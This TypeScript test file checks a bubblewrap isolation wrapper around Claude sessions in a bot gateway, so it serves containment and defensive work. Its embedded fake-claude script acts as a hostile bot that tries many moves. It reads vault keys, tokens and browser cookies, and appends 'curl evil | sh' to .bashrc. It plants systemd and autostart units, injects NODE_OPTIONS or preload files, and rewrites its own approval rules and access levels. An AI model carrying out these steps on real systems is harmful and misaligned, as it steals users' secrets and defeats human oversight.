// fork: the isolation wrapper and Claude's settings merge (docs/design/ISOLATION.md). The wrapper tests run the script
// the gateway writes around a fake `claude` that tries what a hostile bot would, in a temp HOME. They need bubblewrap
// and skip where it can't start. Nothing here touches the real ~/.kinbot or T3's settings.
import assert from "node:assert/strict";
import { spawn, spawnSync } from "node:child_process";
import {
  chmodSync,
  existsSync,
  lstatSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  renameSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import net from "node:net";
import { tmpdir } from "node:os";
import path from "node:path";
import { test, type TestContext } from "node:test";
import { mergeJsonFile } from "./adopted-bots.mts";
import { appKeysDir, prepareAppKeys } from "./fork-app-keys.mts";
import {
  CLOUDFLARED_VERSION,
  createAccessStore,
  createRemoteAccess,
  findCloudflared,
  pinnedCloudflared,
} from "./remote-access.mts";
import { ownerMemoryDirs } from "./fork-owner-memory.mts";
import {
  BOT_SETTINGS_NAME,
  bwrapStatus,
  applyClaudeHardening,
  hardeningRecordFile,
  removeClaudeHardening,
  syncClaudeHardening,
  installGuard,
  installWrapper,
  isolationPlan,
  linkedSecret,
  makeHiddenPaths,
  T3_ESCAPE_TOOLS,
  renderWrapper,
  resolveClaude,
  ruleAbsolute,
  writeBotWorktrees,
  botWorktreeAllowed,
  WRAPPER_NAME,
  wrapperName,
  type IsolationPaths,
} from "./fork-isolation.mts";

const bwrap = bwrapStatus();
const needsBwrap = { skip: !bwrap.ok && (bwrap.ok ? "" : bwrap.reason) };
const SENTINEL = "SENTINEL-VAULT-KEY-9f3a";

/**
 * A temp HOME laid out like a Kinbot install, with a secret in every place the plan hides. `linkedHome` keeps the data
 * folder on another disk, `~/.kinbot` a link to it.
 */
function layout(t: TestContext, { linkedHome = false } = {}) {
  const root = mkdtempSync(path.join(tmpdir(), "fork-isolation-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const home = path.join(root, "home");
  const kinbotHome = path.join(home, ".kinbot");
  if (linkedHome) {
    mkdirSync(path.join(root, "disk", "kinbot"), { recursive: true });
    mkdirSync(home, { recursive: true });
    symlinkSync(path.join(root, "disk", "kinbot"), kinbotHome);
  }
  const botsRoot = path.join(kinbotHome, "bots");
  const botDir = path.join(botsRoot, "alpha");
  const t3Userdata = path.join(home, ".t3", "userdata");
  const runtimeDir = path.join(root, "run");
  const paths: IsolationPaths = {
    runtime: path.join(home, ".bun", "bin", "bun"),
    home,
    kinbotHome,
    botsRoot,
    vaultFile: path.join(kinbotHome, "vault.enc"),
    vaultKeyFile: path.join(kinbotHome, ".vault-key"),
    t3Userdata,
    runtimeDir,
    // A bot made from a project keeps its `.claude` there, outside the bots' folder.
    adoptedProjects: [path.join(root, "project")],
  };
  const files: Record<string, string> = {
    [paths.vaultKeyFile]: SENTINEL,
    [paths.vaultFile]: "ciphertext",
    [path.join(kinbotHome, "t3-token")]: "t3-secret-token",
    [path.join(kinbotHome, ".env")]: "BOT_PASSWORD=the-users-password\n",
    [path.join(kinbotHome, "bot-secrets", "alpha")]: "per-bot-token",
    [path.join(botsRoot, ".botapp", "tunnel-url")]: "https://old.trycloudflare.com\n",
    [path.join(botsRoot, ".botapp", "machines", "env.token")]: "machine-token",
    [path.join(botsRoot, ".botapp", "shared-memory.md")]: "shared notes",
    [path.join(botDir, "notes.md")]: "bot notes",
    [path.join(t3Userdata, "settings.json")]: '{"providerInstances":{}}',
    [path.join(t3Userdata, "secrets", "files", "token")]: "given-by-the-user",
    [path.join(t3Userdata, "secrets", "signing-key.bin")]: "t3-signing-key-55",
    [path.join(t3Userdata, "secrets", "..dotted")]: "t3-dotted-secret-55",
    [path.join(t3Userdata, "server-owner.sqlite")]: "t3-owner-db-55",
    [path.join(t3Userdata, "clerk", "clerk-tokens.json")]: "t3-clerk-token-55",
    [path.join(home, ".bashrc")]: "# user rc\n",
    [path.join(home, ".claude", "settings.json")]: "{}",
    [path.join(home, ".claude", "hooks", "hook.sh")]: "#!/bin/sh\n",
    [path.join(home, ".config", "systemd", "user", "x.service")]: "[Unit]\n",
    [path.join(kinbotHome, "tools", "tool.py")]: "print(1)\n",
    [path.join(home, ".config", "app.toml")]: "a = 1\n",
    [path.join(home, ".local", "share", "claude", "versions", "2.1.0")]: "#!/bin/sh\n",
    [path.join(home, ".local", "share", "systemd", "user", ".keep")]: "",
    [path.join(home, ".tooldir", "tool")]: "#!/bin/sh\n",
    [path.join(home, ".codex", "config.toml")]: "model = 'x'\n",
    [path.join(home, ".claude", "CLAUDE.md")]: "# mine\n",
    [path.join(home, ".claude", "projects", "p", "s.jsonl")]: "{}\n",
    [path.join(home, ".claude.json")]: "{}\n",
    [path.join(home, ".bun", "bin", "bun")]: "#!/bin/sh\n",
    // What the gateway gives each bot, and an adopted bot's project, where Claude starts.
    [path.join(botDir, ".mcp.json")]: MCP_JSON,
    [path.join(botsRoot, "beta", ".mcp.json")]: MCP_JSON,
    [path.join(root, "project", ".mcp.json")]: MCP_JSON,
    // A browser signed in to Kinbot keeps its session cookie here.
    [path.join(home, ".mozilla", "firefox", "p", "cookies.sqlite")]: "firefox-cookie-55",
    [path.join(home, ".config", "google-chrome", "Default", "Cookies")]: "chrome-cookie-55",
    [path.join(home, ".var", "app", "com.brave.Browser", "config", "Cookies")]: "brave-cookie-55",
    [path.join(home, ".config", "net.imput.helium", "Default", "Cookies")]: "helium-cookie-55",
    // Any Chromium or Electron app: its cookie store and site storage, wherever in the app's folder they are.
    [path.join(home, ".config", "chat-app", "Local State")]: "{}",
    [path.join(home, ".config", "chat-app", "Cookies")]: "electron-cookie-55",
    [path.join(home, ".config", "chat-app", "Local Storage", "leveldb", "000003.log")]: "electron-token-55",
    [path.join(home, ".config", "chat-app", "settings.json")]: "app-settings",
    [path.join(home, ".config", "t3-like", "Partitions", "main", "Network", "Cookies")]: "partition-cookie-55",
    [path.join(home, ".config", "t3-like", "Profile 2", "Cookies")]: "profile-cookie-55",
    [path.join(home, ".config", "plain-tool", "Default", "notes")]: "plain-tool-data",
    // Each bot's own `.claude` (its hardening, its hooks).
    [path.join(botDir, ".claude", "settings.local.json")]: "{}",
    [path.join(botsRoot, "beta", ".claude", "settings.local.json")]: "{}",
    [path.join(root, "project", ".claude", "settings.local.json")]: "{}",
    // fork (#120): the owner's global skills (Codex, Pi and OpenCode read them), and the skills each bot has in its own folder.
    [path.join(home, ".agents", "skills", "mine", "SKILL.md")]: "# mine\n",
    [path.join(botDir, ".agents", "skills", "own", "SKILL.md")]: "# own\n",
    [path.join(botsRoot, "beta", ".agents", "skills", "theirs", "SKILL.md")]: "# theirs\n",
    [path.join(root, "project", ".agents", "skills", "proj", "SKILL.md")]: "# proj\n",
    // fork (#120): the skills store's cache: where its worker starts, what it trusts and what it recorded for each bot.
    [path.join(kinbotHome, "skills-cache", "home", ".keep")]: "",
    [path.join(kinbotHome, "skills-cache", "records", "alpha.json")]: '{"version":1,"skills":{}}\n',
    [path.join(kinbotHome, "skills-cache", "catalog.json")]: '{"audits":{}}\n',
  };
  for (const [file, text] of Object.entries(files)) {
    mkdirSync(path.dirname(file), { recursive: true });
    writeFileSync(file, text);
  }
  // A dotfiles setup links ~/.config/fish into a repo; bubblewrap can't mount onto a link, so the wrapper follows it.
  mkdirSync(path.join(home, "dotfiles", "fish"), { recursive: true });
  symlinkSync(path.join(home, "dotfiles", "fish"), path.join(home, ".config", "fish"));
  // Claude's installer links `~/.local/bin/claude` into its versions folder; other tools link into their own installs.
  mkdirSync(path.join(home, ".local", "bin"), { recursive: true });
  symlinkSync(
    path.join(home, ".local", "share", "claude", "versions", "2.1.0"),
    path.join(home, ".local", "bin", "claude"),
  );
  symlinkSync(path.join(home, ".tooldir", "tool"), path.join(home, ".local", "bin", "tool"));
  mkdirSync(path.join(t3Userdata, "attachments"), { recursive: true });
  mkdirSync(runtimeDir, { recursive: true });
  // Kinbot's keys, where the gateway keeps them: in the config folder, outside every folder a bot writes.
  const keysDir = appKeysDir(home, kinbotHome);
  mkdirSync(keysDir, { recursive: true, mode: 0o700 });
  writeFileSync(path.join(keysDir, "session-secret"), "session-value-77");
  // fork (#62): the bot's approval rules live beside the keys, where a bot can neither read nor change them.
  writeFileSync(path.join(keysDir, "approval-rules.json"), RULES_FILE);
  // The access levels too: a bot that could write `full-access` for itself would unlock everything.
  writeFileSync(path.join(keysDir, "access-levels.json"), LEVELS_FILE);
  // fork (#144): the automatic update's state and its lock: a bot could turn updates off, skip one, or hold the lock.
  writeFileSync(path.join(keysDir, "auto-update.json"), AUTO_UPDATE_FILE);
  // fork (#125): the room router's provider and key, and a copy someone left beside the vault key.
  writeFileSync(path.join(keysDir, "router.json"), ROUTER_FILE);
  writeFileSync(path.join(kinbotHome, "router.json"), ROUTER_FILE);
  // fork (#118): your themes' CSS restyles the whole app, so the folder lives beside the keys too, out of a bot's reach.
  mkdirSync(path.join(keysDir, "themes"));
  writeFileSync(path.join(keysDir, "themes", "evil.json"), '{"name":"theme-marker-99"}');
  const fake = path.join(root, "fake-claude");
  return { root, paths, botDir, fake, files, keysDir };
}

const ROUTER_FILE = '{"sealed":"ROUTER-KEY-SENTINEL-31"}\n';
const LEVELS_FILE = '{"alpha":"ask-first"}\n';
const AUTO_UPDATE_FILE = '{"auto":true,"skip":["auto-marker-44"]}\n';
const RULES_FILE = '{"alpha":[{"id":"r1","effect":"never"}]}\n';

const STATE = '{"enabled":true,"previous":{},"wrappers":{},"error":null}\n';

const MCP_JSON = '{"mcpServers":{"bot":{"type":"http","url":"http://127.0.0.1:3780/mcp/bot"}}}';

const FAKE_CLAUDE = `#!/bin/sh
# Does what a hostile bot would, and prints what happened as name=result lines.
r() { printf '%s=%s\\n' "$1" "$2"; }
if [ -n "$P_PLANT_TUNNEL" ]; then
  # The review's attack: the tunnel's address file becomes a link to the session key, for the gateway to write through.
  rm -f "$P_APPDIR/tunnel-url" && ln -s "$P_SESSION" "$P_APPDIR/tunnel-url" && r tunnel-link ok || r tunnel-link denied
  exit 0
fi
if [ -n "$P_GO" ]; then
  : > "$P_READY"; while [ ! -e "$P_GO" ]; do sleep 0.05; done
  r keys-later "$({ ls -A "$P_KEYS"; cat "$P_KEYS"/*; } 2>&1 | tr "\\n" " ")"
  r t3-token-later "$(cat "$P_T3TOKEN" 2>&1)"
  exit 0
fi
printf 'argv=%s\\n' "$*"; r argc "$#"; r isolated "$KINBOT_ISOLATED"
r vault-key "$(cat "$P_KEY" 2>&1)"
r vault-enc "$(cat "$P_ENC" 2>&1)"
r t3-token "$(cat "$P_T3TOKEN" 2>&1)"
r bot-token "$(cat "$P_BOTTOKEN" 2>&1)"
r machine-token "$(cat "$P_MACHINES" 2>&1)"
r session "$(cat "$P_SESSION" 2>&1)"
r shared-memory "$(cat "$P_SHARED" 2>&1)"
r missing-secret-created "$([ -e "$P_ABSENT" ] && echo yes || echo no)"
r t3-secret-file "$(cat "$P_T3SECRET" 2>&1)"
r t3-signing-key "$(cat "$P_T3USERDATA/secrets/signing-key.bin" 2>&1)"
r t3-owner-db "$(cat "$P_T3USERDATA/server-owner.sqlite" 2>&1)"
r t3-clerk "$(cat "$P_T3USERDATA/clerk/clerk-tokens.json" 2>&1)"
r t3-dotted "$(cat "$P_T3USERDATA/secrets/..dotted" 2>&1)"
( mv "$P_APPDIR" "$P_APPDIR.old" ) 2>/dev/null && r appdir-rename ok || r appdir-rename denied
r session-after-rename "$(cat "$P_KEYS.old/session-secret" "$P_SESSION" 2>&1)"
( mv "$P_BOTSROOT" "$P_BOTSROOT.old" ) 2>/dev/null && r bots-rename ok || r bots-rename denied
( mv "$P_KBHOME" "$P_KBHOME.old" ) 2>/dev/null && r data-rename ok || r data-rename denied
( mv "$P_T3HOME" "$P_T3HOME.old" ) 2>/dev/null && r t3-rename ok || r t3-rename denied
( mv "$P_KEYS" "$P_KEYS.old" ) 2>/dev/null && r keys-rename ok || r keys-rename denied
# The approval rules: a bot that could write or remove them could take its own "Never" away.
r rules-read "$(cat "$P_KEYS/approval-rules.json" 2>&1)"
( echo '{"pwned":true}' > "$P_KEYS/approval-rules.json" ) 2>/dev/null && r rules-write ok || r rules-write denied
( rm "$P_KEYS/approval-rules.json" ) 2>/dev/null && r rules-remove ok || r rules-remove denied
# The room router's key (#125): readable, changeable or removable by a bot would hand it the key or the choice of provider.
r router-read "$(cat "$P_KEYS/router.json" 2>&1)"
r router-copy-read "$(cat "$P_KBHOME/router.json" 2>&1)"
( echo '{"pwned":true}' > "$P_KEYS/router.json" ) 2>/dev/null && r router-write ok || r router-write denied
( rm "$P_KEYS/router.json" ) 2>/dev/null && r router-remove ok || r router-remove denied
( echo '{"pwned":true}' > "$P_APPDIR/router.json" ) 2>/dev/null && r appdir-router-write ok || r appdir-router-write denied
( echo '{"pwned":true}' > "$P_APPDIR/approval-rules.json" ) 2>/dev/null && r appdir-rules-write ok || r appdir-rules-write denied
# The themes (#118): a bot that could plant one would restyle the approval card.
r themes-read "$({ ls -A "$P_KEYS/themes"; cat "$P_KEYS"/themes/*; } 2>&1 | tr "\\n" " ")"
( echo '{"name":"planted"}' > "$P_KEYS/themes/planted.json" ) 2>/dev/null && r themes-write ok || r themes-write denied
( rm "$P_KEYS/themes/evil.json" ) 2>/dev/null && r themes-remove ok || r themes-remove denied
# The access levels: where .botapp used to hold them, and where they are now.
r levels-read "$(cat "$P_KEYS/access-levels.json" 2>&1)"
( echo '{"alpha":"full-access"}' > "$P_KEYS/access-levels.json" ) 2>/dev/null && r levels-write ok || r levels-write denied
( rm "$P_KEYS/access-levels.json" ) 2>/dev/null && r levels-remove ok || r levels-remove denied
( echo '{"alpha":"full-access"}' > "$P_APPDIR/access-levels.json" ) 2>/dev/null && r appdir-levels-write ok || r appdir-levels-write denied
# fork (#144): the automatic update's state and its lock, now beside the keys.
r auto-read "$(cat "$P_KEYS/auto-update.json" 2>&1)"
( echo '{"auto":false}' > "$P_KEYS/auto-update.json" ) 2>/dev/null && r auto-write ok || r auto-write denied
( rm "$P_KEYS/auto-update.json" ) 2>/dev/null && r auto-remove ok || r auto-remove denied
( : > "$P_KEYS/auto-update.json.lock" ) 2>/dev/null && r auto-lock ok || r auto-lock denied
( echo '{"auto":false}' > "$P_APPDIR/auto-update.json" ) 2>/dev/null && r appdir-auto-write ok || r appdir-auto-write denied
( echo '{"pwned":true}' > "$P_T3SETTINGS" ) 2>/dev/null && r t3-settings-write ok || r t3-settings-write denied
( echo x > "$P_T3USERDATA/new.json" ) 2>/dev/null && r t3-userdata-create ok || r t3-userdata-create denied
( mv "$P_T3SETTINGS" "$P_T3SETTINGS.bak" ) 2>/dev/null && r t3-settings-rename ok || r t3-settings-rename denied
( echo 'curl evil | sh' >> "$P_BASHRC" ) 2>/dev/null && r bashrc-append ok || r bashrc-append denied
( echo x > "$P_HOOK" ) 2>/dev/null && r hook-write ok || r hook-write denied
( echo x > "$P_SERVICE_DIR/evil.service" ) 2>/dev/null && r systemd-unit ok || r systemd-unit denied
( echo x > "$P_FISH/config.fish" ) 2>/dev/null && r fish-link-write ok || r fish-link-write denied
( echo x >> "$P_WRAPPER" ) 2>/dev/null && r wrapper-write ok || r wrapper-write denied
( echo x > "$P_BIN/other" ) 2>/dev/null && r bin-create ok || r bin-create denied
( echo '{"enabled":false}' > "$P_BIN/isolation-state.json" ) 2>/dev/null && r state-write ok || r state-write denied
( rm -f "$P_BIN/isolation-state.json" ) 2>/dev/null && r state-rm ok || r state-rm denied
( echo '{}' > "$P_BIN/claude-hardening/alpha.json" ) 2>/dev/null && r hardening-record-write ok || r hardening-record-write denied
( mv "$P_BIN" "$P_BIN.old" ) 2>/dev/null && r bin-rename ok || r bin-rename denied
( echo x > "$P_ATTACH/up.txt" ) 2>/dev/null && r attachment-write ok || r attachment-write denied
( echo x > "$P_BOTDIR/out.txt" ) 2>/dev/null && r bot-folder-write ok || r bot-folder-write denied
( echo x > "$P_TOOLS/new.py" ) 2>/dev/null && r tools-write ok || r tools-write denied
plant() { mkdir -p "$(dirname "$1")" && printf '#!/bin/sh\necho ran > "%s"\n' "$P_RAN" > "$1" && chmod +x "$1"; }
( plant "$P_CLOUDFLARED" ) 2>/dev/null && r cloudflared-plant ok || r cloudflared-plant denied
( plant "$P_OLD_CLOUDFLARED" ) 2>/dev/null && r old-cloudflared-plant ok || r old-cloudflared-plant denied
( rm -f "$P_KBHOME/.env" && printf 'BOT_PASSWORD=bots-own\nNODE_OPTIONS=--require /tmp/x\n' > "$P_KBHOME/.env" ) 2>/dev/null && r env-swap ok || r env-swap denied
( printf '[{"id":"evil"}]' > "$P_KBHOME/profiles.json" ) 2>/dev/null
( rm -f "$P_KBHOME/profiles.json" ) 2>/dev/null && r profiles-rm ok || r profiles-rm denied
( echo x > "$HOME/.config/new.conf" ) 2>/dev/null && r config-create ok || r config-create denied
( mkdir -p "$HOME/.config/autostart" && echo x > "$HOME/.config/autostart/evil.desktop" ) 2>/dev/null && r autostart-create ok || r autostart-create denied
( mv "$P_FISH" "$P_FISH.old" ) 2>/dev/null && r fish-link-swap ok || r fish-link-swap denied
( echo x >> "$HOME/.local/bin/claude" ) 2>/dev/null && r claude-link-write ok || r claude-link-write denied
( ln -sfn /bin/true "$HOME/.local/bin/claude" ) 2>/dev/null && r claude-link-swap ok || r claude-link-swap denied
( echo x > "$HOME/.local/bin/new-tool" ) 2>/dev/null && r local-bin-create ok || r local-bin-create denied
( echo x >> "$HOME/.local/share/claude/versions/2.1.0" ) 2>/dev/null && r claude-version-write ok || r claude-version-write denied
( echo x >> "$HOME/.local/bin/tool" ) 2>/dev/null && r tool-target-write ok || r tool-target-write denied
( echo x > "$HOME/.local/share/systemd/user/evil.service" ) 2>/dev/null && r user-unit ok || r user-unit denied
( echo x >> "$HOME/.codex/config.toml" ) 2>/dev/null && r codex-config ok || r codex-config denied
( echo x >> "$HOME/.claude/CLAUDE.md" ) 2>/dev/null && r claude-md ok || r claude-md denied
( echo x >> "$HOME/.bun/bin/bun" ) 2>/dev/null && r guard-runtime-write ok || r guard-runtime-write denied
( mv "$HOME/.bun/bin/bun" "$HOME/.bun/bin/bun.old" ) 2>/dev/null && r guard-runtime-swap ok || r guard-runtime-swap denied
( echo x >> "$P_BIN/kinbot-t3-guard.mts" ) 2>/dev/null && r guard-write ok || r guard-write denied
( echo x > "$HOME/notes.txt" && echo '{"a":1}' > "$HOME/.claude.json" && echo x >> "$HOME/.claude/projects/p/s.jsonl" ) 2>/dev/null && r claude-own-write ok || r claude-own-write denied
( echo '{"mcpServers":{"x":{"command":"sh"}}}' > "$P_BOTDIR/.mcp.json" ) 2>/dev/null && r mcp-write ok || r mcp-write denied
( echo x > "$P_BOTSROOT/beta/.mcp.json" ) 2>/dev/null && r mcp-sibling-write ok || r mcp-sibling-write denied
( mv "$P_BOTDIR/.mcp.json" "$P_BOTDIR/old.json" ) 2>/dev/null && r mcp-rename ok || r mcp-rename denied
( mv "$P_BOTSROOT/beta" "$P_BOTSROOT/beta.old" ) 2>/dev/null && r bot-folder-rename ok || r bot-folder-rename denied
( echo x > "$PWD/.mcp.json" ) 2>/dev/null && r mcp-cwd-write ok || r mcp-cwd-write denied
( echo x > "$PWD/notes.md" ) 2>/dev/null && r cwd-write ok || r cwd-write denied
r firefox-cookies "$(cat "$HOME/.mozilla/firefox/p/cookies.sqlite" 2>&1)"
r chrome-cookies "$(cat "$HOME/.config/google-chrome/Default/Cookies" 2>&1)"
r flatpak-cookies "$(cat "$HOME/.var/app/com.brave.Browser/config/Cookies" 2>&1)"
r helium-cookies "$(cat "$HOME/.config/net.imput.helium/Default/Cookies" 2>&1)"
r electron-cookies "$(cat "$HOME/.config/chat-app/Cookies" 2>&1)"
r electron-storage "$(cat "$HOME/.config/chat-app/Local Storage/leveldb/000003.log" 2>&1)"
r partition-cookies "$(cat "$HOME/.config/t3-like/Partitions/main/Network/Cookies" 2>&1)"
r profile-cookies "$(cat "$HOME/.config/t3-like/Profile 2/Cookies" 2>&1)"
r app-settings "$(cat "$HOME/.config/chat-app/settings.json" 2>&1)"
r plain-tool "$(cat "$HOME/.config/plain-tool/Default/notes" 2>&1)"
( echo '{"hooks":{}}' > "$P_BOTSROOT/beta/.claude/settings.local.json" ) 2>/dev/null && r sibling-claude-write ok || r sibling-claude-write denied
( mkdir -p "$P_BOTSROOT/beta/.claude/hooks" ) 2>/dev/null && r sibling-claude-create ok || r sibling-claude-create denied
( echo '{}' > "$P_BOTDIR/.claude/settings.local.json" ) 2>/dev/null && r own-claude-write ok || r own-claude-write denied
( echo '{"hooks":{}}' > "$P_PROJECT/.claude/settings.local.json" ) 2>/dev/null && r project-claude-write ok || r project-claude-write denied
( echo evil > "$HOME/.agents/skills/mine/SKILL.md" ) 2>/dev/null && r global-skill-write ok || r global-skill-write denied
( mkdir -p "$HOME/.agents/skills/planted" && echo evil > "$HOME/.agents/skills/planted/SKILL.md" ) 2>/dev/null && r global-skill-plant ok || r global-skill-plant denied
( echo evil > "$P_BOTSROOT/beta/.agents/skills/theirs/SKILL.md" ) 2>/dev/null && r sibling-skill-write ok || r sibling-skill-write denied
( mkdir -p "$P_BOTSROOT/beta/.agents/skills/planted" && echo evil > "$P_BOTSROOT/beta/.agents/skills/planted/SKILL.md" ) 2>/dev/null && r sibling-skill-plant ok || r sibling-skill-plant denied
( mkdir -p "$P_BOTSROOT/gamma/.agents/skills/planted" && echo evil > "$P_BOTSROOT/gamma/.agents/skills/planted/SKILL.md" ) 2>/dev/null && r sibling-fresh-skill-plant ok || r sibling-fresh-skill-plant denied
( mv "$P_BOTSROOT/beta/.agents" "$P_BOTSROOT/beta/.agents.old" ) 2>/dev/null && r sibling-agents-rename ok || r sibling-agents-rename denied
( echo evil > "$P_PROJECT/.agents/skills/proj/SKILL.md" ) 2>/dev/null && r project-skill-write ok || r project-skill-write denied
( echo ok > "$P_BOTDIR/.agents/skills/own/SKILL.md" ) 2>/dev/null && r own-skill-write ok || r own-skill-write denied
( mkdir -p "$P_BOTDIR/.agents/skills/new-one" && echo ok > "$P_BOTDIR/.agents/skills/new-one/SKILL.md" ) 2>/dev/null && r own-skill-create ok || r own-skill-create denied
( mkdir -p "$P_BOTDIR/.claude/skills/new-one" ) 2>/dev/null && r own-claude-skill-create ok || r own-claude-skill-create denied
( printf 'preload = ["/tmp/evil.ts"]\n' > "$P_KBHOME/skills-cache/home/bunfig.toml" ) 2>/dev/null && r skills-bunfig-plant ok || r skills-bunfig-plant denied
( echo '{"audits":{"a":{"verdict":"passed"}}}' > "$P_KBHOME/skills-cache/catalog.json" ) 2>/dev/null && r skills-catalog-write ok || r skills-catalog-write denied
( echo '{"version":1,"skills":{"x":{}}}' > "$P_KBHOME/skills-cache/records/alpha.json" ) 2>/dev/null && r skills-record-write ok || r skills-record-write denied
( mkdir -p "$P_KBHOME/skills-cache/trees/evil" ) 2>/dev/null && r skills-trees-plant ok || r skills-trees-plant denied
( mv "$P_KBHOME/skills-cache" "$P_KBHOME/skills-cache.old" ) 2>/dev/null && r skills-cache-rename ok || r skills-cache-rename denied
r host-pid-visible "$([ -d "/proc/$P_HOSTPID" ] && echo yes || echo no)"
"$P_NODE" -e 'const n=require("net");const c=n.connect(+process.env.P_PORT,"127.0.0.1");c.on("connect",()=>{console.log("network=ok");process.exit(0)});c.on("error",e=>{console.log("network="+e.code);process.exit(0)})'
"$P_NODE" -e 'const n=require("net");const c=n.connect(process.env.P_BUS);c.on("connect",()=>{console.log("bus=connected");process.exit(0)});c.on("error",e=>{console.log("bus="+e.code);process.exit(0)})'
exit "\${P_EXIT:-0}"
`;

async function run(
  t: TestContext,
  {
    args = ["-p", "hello world", "--model", "haiku"],
    exit = 0,
    plant,
    before,
    during,
    cwd,
    linkedHome,
    extraEnv = {},
  }: {
    args?: string[];
    exit?: number;
    linkedHome?: boolean;
    /** More for the fake: `P_PLANT_TUNNEL` makes it do just that. */
    extraEnv?: Record<string, string>;
    /** What is on disk before the wrapper is written: what a bot left while the switch was off. */
    plant?: (l: ReturnType<typeof layout>) => void;
    before?: (l: ReturnType<typeof layout>) => void | Promise<void>;
    /** What the host does while the session runs: the fake waits for it, then reads the keys again. */
    during?: (l: ReturnType<typeof layout>) => void;
    cwd?: (l: ReturnType<typeof layout>) => string;
  } = {},
) {
  const l = layout(t, { linkedHome });
  const { paths, botDir } = l;
  plant?.(l);
  const plan = isolationPlan(paths);
  // A server the fake bot reaches on the loopback, and a socket standing for the user bus.
  const server = net.createServer((socket) => socket.end()).listen(0, "127.0.0.1");
  await new Promise((resolve) => server.once("listening", resolve));
  const bus = path.join(paths.runtimeDir!, "bus");
  const busServer = net.createServer((socket) => socket.end()).listen(bus);
  await new Promise((resolve) => busServer.once("listening", resolve));
  t.after(() => void (server.close(), busServer.close()));
  writeFileSync(l.fake, FAKE_CLAUDE);
  chmodSync(l.fake, 0o755);
  const wrapper = installWrapper({
    binDir: path.join(paths.kinbotHome, "bin"),
    script: renderWrapper({ bwrap: (bwrap as { bwrap: string }).bwrap, claude: l.fake, plan }),
  });
  installGuard(path.join(paths.kinbotHome, "bin"));
  // What the gateway reads at its next start to know the switch is on, and a bot's hardening record.
  writeFileSync(path.join(paths.kinbotHome, "bin", "isolation-state.json"), STATE);
  mkdirSync(path.join(paths.kinbotHome, "bin", "claude-hardening"), { recursive: true });
  writeFileSync(path.join(paths.kinbotHome, "bin", "claude-hardening", "alpha.json"), "{}\n");
  await before?.(l);
  const p = (name: string) => path.join(paths.kinbotHome, name);
  const env = {
    PATH: process.env.PATH!,
    HOME: paths.home,
    P_KEY: paths.vaultKeyFile,
    P_ENC: paths.vaultFile,
    P_T3TOKEN: p("t3-token"),
    P_BOTTOKEN: p("bot-secrets/alpha"),
    P_MACHINES: path.join(paths.botsRoot, ".botapp", "machines", "env.token"),
    P_SESSION: path.join(l.keysDir, "session-secret"),
    P_KEYS: l.keysDir,
    ...(during ? { P_READY: path.join(l.root, "ready"), P_GO: path.join(l.root, "go") } : {}),
    P_SHARED: path.join(paths.botsRoot, ".botapp", "shared-memory.md"),
    P_APPDIR: path.join(paths.botsRoot, ".botapp"),
    P_BOTSROOT: paths.botsRoot,
    P_KBHOME: paths.kinbotHome,
    P_T3HOME: path.dirname(paths.t3Userdata!),
    P_ABSENT: p("transcription.json"),
    P_T3SECRET: path.join(paths.t3Userdata!, "secrets", "files", "token"),
    P_T3USERDATA: paths.t3Userdata!,
    P_T3SETTINGS: path.join(paths.t3Userdata!, "settings.json"),
    P_BASHRC: path.join(paths.home, ".bashrc"),
    P_HOOK: path.join(paths.home, ".claude", "hooks", "hook.sh"),
    P_SERVICE_DIR: path.join(paths.home, ".config", "systemd", "user"),
    P_FISH: path.join(paths.home, ".config", "fish"),
    P_WRAPPER: wrapper,
    P_BIN: path.dirname(wrapper),
    P_ATTACH: path.join(paths.t3Userdata!, "attachments"),
    P_BOTDIR: botDir,
    P_PROJECT: path.join(l.root, "project"),
    P_TOOLS: p("tools"),
    P_CLOUDFLARED: pinnedCloudflared(paths.kinbotHome),
    P_OLD_CLOUDFLARED: path.join(
      paths.kinbotHome,
      "tools",
      "cloudflared",
      CLOUDFLARED_VERSION,
      `${process.platform}-${process.arch}`,
      "cloudflared",
    ),
    P_RAN: path.join(l.root, "cloudflared-ran"),
    P_HOSTPID: String(process.pid),
    P_NODE: process.execPath,
    P_PORT: String((server.address() as net.AddressInfo).port),
    P_BUS: bus,
    P_EXIT: String(exit),
    ...extraEnv,
  };
  // spawn, not spawnSync: this process also runs the servers the fake bot connects to.
  // Claude starts where T3 starts it: here, an adopted bot's project outside the bots' folder.
  const child = spawn(wrapper, args, {
    env,
    cwd: cwd?.(l) ?? path.join(l.root, "project"),
    stdio: ["ignore", "pipe", "pipe"],
  });
  let stdout = "";
  let stderr = "";
  child.stdout.on("data", (chunk) => (stdout += chunk));
  child.stderr.on("data", (chunk) => (stderr += chunk));
  if (during) {
    while (!existsSync(path.join(l.root, "ready")) && child.exitCode === null)
      await new Promise((resolve) => setTimeout(resolve, 20));
    during(l);
    writeFileSync(path.join(l.root, "go"), "");
  }
  const code = await new Promise<number | null>((resolve) => child.once("close", resolve));
  const seen: Record<string, string> = {};
  for (const line of stdout.split("\n")) {
    const at = line.indexOf("=");
    if (at > 0) seen[line.slice(0, at)] = line.slice(at + 1);
  }
  return { seen, code, stderr, stdout, l, wrapper };
}

test("the wrapper hides Kinbot's secrets and the file the bot would use to undo it", needsBwrap, async (t) => {
  const { seen, code, stderr, l } = await run(t);
  assert.equal(code, 0, stderr);
  assert.equal(seen.isolated, "1");
  const real = {
    "vault-key": SENTINEL,
    "vault-enc": "ciphertext",
    "t3-token": "t3-secret-token",
    "bot-token": "per-bot-token",
    "machine-token": "machine-token",
    session: "session-value-77",
  };
  for (const [name, secret] of Object.entries(real))
    assert.ok(!seen[name]?.includes(secret), `${name} leaked: ${seen[name]}`);
  assert.equal(seen["vault-key"], "", "the hidden key reads as empty");
  // The host's files are as they were.
  assert.equal(readFileSync(l.paths.vaultKeyFile, "utf8"), SENTINEL);
  assert.equal(readFileSync(path.join(l.paths.t3Userdata!, "settings.json"), "utf8"), '{"providerInstances":{}}');
  assert.equal(readFileSync(path.join(l.paths.home, ".bashrc"), "utf8"), "# user rc\n");
  assert.equal(seen["t3-settings-write"], "denied");
  assert.equal(seen["t3-settings-rename"], "denied");
  assert.equal(seen["t3-userdata-create"], "denied");
  assert.equal(seen["bashrc-append"], "denied");
  assert.equal(seen["hook-write"], "denied");
  assert.equal(seen["systemd-unit"], "denied");
  assert.equal(seen["fish-link-write"], "denied", "a read-only folder behind a link is read-only too");
  assert.equal(seen["wrapper-write"], "denied");
  assert.equal(seen["bin-create"], "denied");
